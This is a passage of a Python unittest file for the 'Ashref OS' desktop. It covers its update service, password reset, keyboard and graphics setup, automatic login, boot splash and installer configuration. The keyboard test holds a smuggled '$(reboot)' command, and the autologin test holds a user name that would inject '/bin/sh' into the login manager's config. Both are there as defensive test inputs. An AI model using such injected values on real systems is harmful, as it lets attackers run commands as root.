        with unittest.mock.patch.multiple(ashrefd, UPDATE_STATE=state, AUTO_VERSIONS=auto, run=fake), unittest.mock.patch.object(ashrefd.time, "sleep"), \
                unittest.mock.patch.object(ashrefd.updates, "channel", return_value={"url": "x"}), unittest.mock.patch.object(ashrefd.updates, "live", return_value=False):
            answers = [ashrefd.Failure("Could not get lock /var/lib/apt/lists/lock"), ""]
            service.CheckForUpdates(1000)                                       # waits while another program holds the lists
            self.assertEqual(len(calls), 2)
            self.assertIn("Dir::Etc::sourceparts=-", calls[0])                  # asks the Ashref OS channel and nothing else
            self.assertEqual((state / "update-checked").stat().st_mode & 0o777, 0o644)
            answers = [ashrefd.Failure("no signature")]
            with self.assertRaises(ashrefd.Failure):
                service.CheckForUpdates(1000)
            self.assertEqual((state / "update-check-error").read_text(), "no signature")
            answers = []
            service.CheckForUpdates(1000)
            self.assertFalse((state / "update-check-error").exists())
            service.InstallUpdate(1000)
            self.assertEqual(calls[-1], ["systemctl", "start", "--no-block", "ashref-update.service"])
            service.SetAutomaticVersions(1000, True)
            self.assertIn('"origin=Ashref OS,label=Ashref OS"', auto.read_text())
            service.SetAutomaticVersions(1000, False)
            service.SetAutomaticVersions(1000, False)
            self.assertFalse(auto.exists())
        with unittest.mock.patch.object(ashrefd.updates, "live", return_value=True), self.assertRaises(ashrefd.Failure):
            service.InstallUpdate(1000)

    def test_commands_report_failures(self):
        self.assertEqual(ashrefd.run(["printf", "ok"]), "ok")
        # A new password set by an administrator also ends a pause after wrong passwords; if that fails, the password stays set.
        calls = []

        def fake(argv, stdin=None, timeout=60):
            calls.append(argv)
            if argv[0] == "faillock":
                raise ashrefd.Failure("no such file")
            return ""
        me = pwd.getpwuid(os.getuid()).pw_name
        with unittest.mock.patch.object(ashrefd, "run", fake), unittest.mock.patch.object(ashrefd.Service, "_regular", staticmethod(lambda name: None)):
            ashrefd.Service().SetPassword(0, me, "a-Long-enough-passphrase-71")
        self.assertEqual(calls, [["chpasswd"], ["faillock", "--conf", "/etc/security/ashref-faillock.conf", "--user", me, "--reset"]])
        with self.assertRaises(ashrefd.Failure) as e:
            ashrefd.run(["sh", "-c", "echo first >&2; echo the reason >&2; exit 3"])
        self.assertEqual(str(e.exception), "the reason")

    def test_interface_matches_the_methods(self):
        import re
        declared = set(re.findall(r'<method name="(\w+)"', ashrefd.XML))
        implemented = {n for n in vars(ashrefd.Service) if n[0].isupper()}
        self.assertEqual(declared, implemented)


class Taskbar(unittest.TestCase):
    def test_dialogs_count_as_part_of_their_window(self):
        from ashref.shell.windows import Windows
        v = lambda i, parent=-1, active=False: {"id": i, "app-id": f"app{i}", "parent": parent, "activated": active}  # noqa: E731
        # 1 has a dialog (2) that has a dialog of its own (3, focused); 4 stands alone; 5's parent is not a listed window.
        got = Windows.without_dialogs({i: d for i, d in ((1, v(1)), (2, v(2, 1)), (3, v(3, 2, True)), (4, v(4)), (5, v(5, 99)))})
        self.assertEqual(sorted(got), [1, 4, 5])
        self.assertTrue(got[1]["activated"])
        self.assertFalse(got[4]["activated"])
        # A loop in the reported parents must not hang the shell.
        self.assertEqual(sorted(Windows.without_dialogs({1: v(1, 2), 2: v(2, 1)})), [1, 2])


class Session(Temp):
    def test_keyboard_from_installer(self):
        from ashref.session import prepare
        for text, expected in (('XKBMODEL="pc105"\nXKBLAYOUT="fr"\nXKBVARIANT="azerty"\n', ("fr", "azerty")), ('XKBLAYOUT=de\n', ("de", "")),
                               ('XKBLAYOUT="us,ara"\nXKBVARIANT=","\n', ("us,ara", ",")), ('# nothing\n', ("us", "")),
                               ('XKBLAYOUT="$(reboot)"\n', ("us", ""))):
            f = self.dir / "keyboard"
            f.write_text(text)
            real = prepare.Path
            with unittest.mock.patch.object(prepare, "Path", lambda p: f if p == "/etc/default/keyboard" else real(p)):
                self.assertEqual(prepare.system_keyboard(), expected, text)

    def test_safe_graphics_option(self):
        import contextlib
        import io
        from ashref.session import prepare
        f = self.dir / "cmdline"
        real = prepare.Path
        for text, expected in (("BOOT_IMAGE=/vmlinuz root=/dev/vda2 quiet ashref.safe nouveau.noaccel=1\n", True), ("quiet splash\n", False),
                               ("quiet ashref.safety=1 xashref.safe\n", False)):
            f.write_text(text)
            with unittest.mock.patch.object(prepare, "Path", lambda p: f if p == "/proc/cmdline" else real(p)):
                self.assertEqual(prepare.safe_graphics(), expected, text)

        def exports(safe: bool, renderer: str) -> list[str]:
            out = io.StringIO()
            with unittest.mock.patch.object(prepare, "safe_graphics", lambda: safe), unittest.mock.patch.object(prepare.glprobe, "renderer", lambda: renderer), \
                    unittest.mock.patch.object(sys, "argv", ["prepare", "--env-only"]), contextlib.redirect_stdout(out):
                self.assertEqual(prepare.main(), 0)
            return out.getvalue().splitlines()
        self.assertEqual(exports(False, "Mesa Intel(R) UHD Graphics 620 (KBL GT2)"), [])
        # A 3D driver is present, but safe graphics was asked for: apps draw with the processor, the compositor is left alone.
        self.assertEqual(exports(True, "Mesa Intel(R) UHD Graphics 620 (KBL GT2)"), ["export GSK_RENDERER=cairo", "export ASHREF_SAFE_GRAPHICS=1"])
        self.assertEqual(exports(False, "llvmpipe (LLVM 19.1.7, 256 bits)"), ["export GSK_RENDERER=cairo", "export ASHREF_COMPOSITOR_ENV=LP_NUM_THREADS=0"])
        # Nothing here may reach the compositor as a Mesa or wlroots switch that forces software drawing: those crash it.
        for line in exports(True, "llvmpipe (LLVM 19.1.7, 256 bits)") + exports(True, "virgl"):
            self.assertNotRegex(line, "LIBGL_ALWAYS_SOFTWARE|MESA_LOADER_DRIVER_OVERRIDE")

    def test_software_renderers_are_recognised(self):
        for name in ("llvmpipe (LLVM 19.1.7, 256 bits)", "softpipe", "Software Rasterizer", ""):
            self.assertTrue(glprobe.is_software(name), name)
        for name in ("Mesa Intel(R) UHD Graphics 620 (KBL GT2)", "AMD Radeon RX 6600 (radeonsi)", "virgl (Mesa Intel)"):
            self.assertFalse(glprobe.is_software(name), name)


class AutomaticLogin(Temp):
    """The [initial_session] block of the login manager's configuration."""

    def setUp(self):
        super().setUp()
        self.path = str(self.dir / "config.toml")
        shutil.copy(ROOT / "packaging/desktop/misc/greetd.toml", self.path)
        self.shipped = Path(self.path).read_text()

    def test_shipped_file_always_shows_the_login_screen(self):
        self.assertEqual(autologin.current(self.path), "")

    def test_set_replace_and_clear(self):
        import tomllib
        autologin.set_user("ada", self.path)
        self.assertEqual(autologin.current(self.path), "ada")
        autologin.set_user("grace", self.path)
        data = tomllib.loads(Path(self.path).read_text())
        self.assertEqual(data["initial_session"], {"command": autologin.SESSION, "user": "grace"})
        self.assertEqual(data["default_session"]["user"], "_greetd")   # the login screen itself is untouched
        self.assertEqual(Path(self.path).read_text().count("[initial_session]"), 1)
        autologin.set_user("", self.path)
        self.assertEqual(Path(self.path).read_text(), self.shipped)
        self.assertEqual(os.stat(self.path).st_mode & 0o777, 0o644)

    def test_names_that_could_alter_the_file_are_refused(self):
        for name in ('x"\ncommand = "/bin/sh', "Root", "a b", "a" * 33, "-x", "ada\n[terminal]"):
            with self.assertRaises(ValueError, msg=name):
                autologin.set_user(name, self.path)
        self.assertEqual(Path(self.path).read_text(), self.shipped)

    def test_unreadable_or_odd_files_mean_no_automatic_login(self):
        self.assertEqual(autologin.current(str(self.dir / "missing.toml")), "")
        Path(self.path).write_text("[initial_session\n")
        self.assertEqual(autologin.current(self.path), "")
        Path(self.path).write_text('[initial_session]\nuser = "Not A Login"\n')
        self.assertEqual(autologin.current(self.path), "")


class BootSplash(unittest.TestCase):
    """Plymouth refuses a whole script over one construct it doesn't know, and the screen then stays black."""

    def test_script_avoids_what_plymouth_cannot_parse(self):
        import re
        text = (ROOT / "data/plymouth/ashref.script").read_text()
        code = "\n".join(re.sub(r'"[^"]*"', '""', line.split("#")[0]) for line in text.splitlines())
        self.assertNotIn("?", code, "Plymouth's script language has no conditional operator")
        self.assertEqual(code.count("{"), code.count("}"))
        self.assertEqual(code.count("("), code.count(")"))
        for image in re.findall(r'Image\("([^"]+)"\)', text):
            self.assertTrue((ROOT / "data/plymouth" / image).is_file(), image)

    def test_boot_menu_theme_is_read_from_boot(self):
        cfg = (ROOT / "packaging/branding/ashref.cfg").read_text()
        self.assertIn("GRUB_THEME=/boot/grub/themes/ashref/theme.txt", cfg)   # /usr is unreadable to GRUB on an encrypted drive


class Scripts(unittest.TestCase):
    """Shell scripts that run as root: they must at least parse, and refuse to act without their inputs."""
    FILES = ["packaging/desktop/misc/refresh-bootloader", "packaging/installer/root/usr/lib/ashref/installer-target",
             "packaging/installer/root/usr/lib/ashref/live-setup", "packaging/installer/root/usr/lib/ashref/start-installer",
             "packaging/desktop/misc/greeter-session", "packaging/desktop/misc/ashref-update", "packaging/desktop/misc/no-display", "packaging/desktop.postinst", "packaging/desktop.prerm", "packaging/installer/postinst",
             "packaging/installer/postrm", "packaging/branding/postinst", "packaging/branding/postrm", "packaging/branding/25_ashref_recovery",
             "packaging/branding/install-boot-theme"]

    def test_syntax(self):
        scripts = [ROOT / f for f in self.FILES] + sorted((ROOT / "packaging/desktop/bin").iterdir()) + sorted((ROOT / "build").glob("*.sh"))
        for f in scripts:
            first = f.read_text().splitlines()[0]
            if "python" in first:
                compile(f.read_text(), str(f), "exec")
                continue
            shell = "bash" if "bash" in first else "sh"
            r = subprocess.run([shell, "-n", str(f)], capture_output=True, text=True)
            self.assertEqual(r.returncode, 0, f"{f}: {r.stderr}")

    def test_bootloader_refresh_needs_root(self):
        if os.getuid() == 0:
            self.skipTest("running as root")
        r = subprocess.run(["sh", str(ROOT / "packaging/desktop/misc/refresh-bootloader")], capture_output=True, text=True)
        self.assertEqual(r.returncode, 1)
        self.assertIn("root", r.stderr)

    def test_installer_keeps_encrypted_installs_startable(self):
        etc = ROOT / "packaging/installer/root/etc/calamares"
        order = [line.split("#")[0].strip()[2:].strip() for line in (etc / "settings.conf").read_text().splitlines()
                 if line.split("#")[0].strip().startswith("- ")]
        # /etc/crypttab only names the key file if it exists when fstab runs; without it the start-up image cannot open the drive.
        self.assertLess(order.index("luksbootkeyfile"), order.index("fstab"))
        self.assertLess(order.index("initramfscfg"), order.index("initramfs"))
        self.assertLess(order.index("grubcfg"), order.index("ashrefboot"))
        layout = (etc / "modules/partition.conf").read_text()
        boot = layout.split('mountPoint: "/boot"')[0].rsplit("- name:", 1)[1]
        self.assertIn("noEncrypt:  true", boot)             # the boot loader reads the kernel without a passphrase
        # LUKS2 (Argon2id) is opened by the kernel, not by GRUB: a layout that would need GRUB to open it is stopped
        # before the system is copied (tests/unit/test_security.py covers the check itself).
        self.assertIn("luksGeneration:                 luks2", layout)
        self.assertEqual(order.index("ashrefcheck"), order.index("partition", order.index("summary")) + 1)

    def test_programs_are_called_where_the_package_puts_them(self):
        """A path such as /usr/bin/ashref-recovery in a unit or script must be the directory the build installs that program into."""
        import re
        build = (ROOT / "build/02-packages.sh").read_text()
        names = {p.name for p in (ROOT / "packaging/desktop/bin").iterdir()}
        home = {n: ("sbin" if f'mv "$D/usr/bin/{n}" "$D/usr/sbin/"' in build else "bin") for n in names}
        self.assertEqual(home["ashref-recovery"], "sbin")
        seen = 0
        for base in ("packaging", "src", "data"):
            for f in (ROOT / base).rglob("*"):
                if not f.is_file() or f.suffix in (".png", ".svg", ".otf", ".pf2", ".jpg"):
                    continue
                for where, name in re.findall(r"/usr/(s?bin)/(ashref-[a-z-]+)", f.read_text(errors="replace")):
                    if name in home:
                        seen += 1
                        self.assertEqual(where, home[name], f"{f.relative_to(ROOT)} calls /usr/{where}/{name}")
        self.assertGreater(seen, 3)

    def test_installer_modules_exist(self):
        """Every installer step named in settings.conf is either shipped by us or is a stock Calamares module with our settings file."""
        etc = ROOT / "packaging/installer/root/etc/calamares"
        text = (etc / "settings.conf").read_text()
        steps = set()
        for line in text.split("sequence:")[1].split("branding:")[0].splitlines():
            line = line.split("#")[0].strip()
            if line.startswith("- ") and not line.startswith(("- show", "- exec")):
                steps.add(line[2:].strip())
        self.assertLessEqual({"ashrefboot", "ashreflogin"}, steps)
        ours = {p.name for p in (ROOT / "packaging/installer/root/usr/lib/ashref/calamares-modules").iterdir()}
        configured = {p.stem for p in (etc / "modules").glob("*.conf")}
        self.assertLessEqual({"ashrefboot", "ashreflogin"}, ours)
        for module in ours:
            self.assertTrue((ROOT / "packaging/installer/root/usr/lib/ashref/calamares-modules" / module / "main.py").is_file(), module)
        no_settings_needed = {"summary", "localecfg", "networkcfg", "hwclock", "initramfscfg"} | ours
        for step in steps:
            name = step.split("@")[0]
            if name == "netinstall":                    # written by the build from the list in ashref.core.sets
                self.assertIn(f"config:   netinstall-{step.split('@')[1]}.conf", text, step)
                self.assertIn('netinstall-$group.conf', (ROOT / "build/02-packages.sh").read_text())
            elif "@" in step:
                self.assertIn(f"config:   {name}-{step.split('@')[1]}.conf", text, step)
                self.assertIn(f"{name}-{step.split('@')[1]}", configured, step)
            elif name not in no_settings_needed:
                self.assertIn(name, configured, f"no modules/{name}.conf")
        self.assertLessEqual(ours, steps)
        branding = (etc / "branding/ashref/branding.desc").read_text()
        for image in ("logo.png", "welcome.png", "slide1.png", "slide4.png", "stylesheet.qss", "check.svg", "side.png", "down.svg", "calamares-sidebar.qml"):
            self.assertTrue((etc / "branding/ashref" / image).is_file(), image)
        self.assertIn("@VERSION@", branding)
        self.assertIn("noexpand", branding)
        self.assertIn("qml6-module-qtquick", (ROOT / "build/packages.list").read_text())      # draws the side; without it the installer shows none


if __name__ == "__main__":
    unittest.main()
